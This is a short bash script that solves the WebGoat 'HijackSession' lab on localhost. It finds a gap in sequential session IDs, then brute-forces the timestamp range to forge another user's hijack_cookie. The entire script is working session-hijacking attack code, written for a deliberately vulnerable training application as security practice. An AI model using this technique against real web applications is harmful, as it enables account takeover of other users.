#!/bin/bash

username=dangthe
password=123456

echo "================= LOGIN ================="
curl -s -c cookie.txt -X POST "http://127.0.0.1:8080/WebGoat/login" \
-d "username=$username&password=$password" > /dev/null

echo "================= SEARCHING SESSION ================="
echo

previousSessionId=""
previousSessionTimestamp=""

for i in $(seq 1 100); do

res=$(curl -i -s -b cookie.txt \
-X POST "http://127.0.0.1:8080/WebGoat/HijackSession/login" \
-d "username=$username&password=$password")

currentSession=$(echo "$res" | grep "Set-Cookie: hijack_cookie" | cut -d'=' -f2 | cut -d';' -f1)

currentSessionId=$(echo $currentSession | cut -d'-' -f1)
currentSessionTimestamp=$(echo $currentSession | cut -d'-' -f2)

echo "$currentSessionId - $currentSessionTimestamp"

if [ -n "$previousSessionId" ]; then
    diff=$((currentSessionId - previousSessionId))

    if [ "$diff" -eq 2 ]; then
        echo
        echo ">>> FOUND GAP!"
        echo "Between: $previousSessionId and $currentSessionId"
        echo

        sessionFoundId=$((previousSessionId + 1))
        sessionStart=$previousSessionTimestamp
        sessionEnd=$currentSessionTimestamp

        break
    fi
fi

previousSessionId=$currentSessionId
previousSessionTimestamp=$currentSessionTimestamp

done

echo
echo "================= BRUTE FORCE ================="
echo "Session ID: $sessionFoundId"
echo "Time range: $sessionStart -> $sessionEnd"
echo

for t in $(seq $sessionStart $sessionEnd); do

response=$(curl -s -b cookie.txt \
--cookie "hijack_cookie=$sessionFoundId-$t" \
-X POST "http://127.0.0.1:8080/WebGoat/HijackSession/login" \
-d "username=$username&password=$password")

# Debug (có thể bỏ nếu không cần)
echo "$sessionFoundId-$t"

# Kiểm tra thành công
if echo "$response" | grep -qi "congrat"; then
    echo "🎉 SUCCESS at $sessionFoundId-$t"
    echo "$response" | grep -i "feedback"
    break
fi

done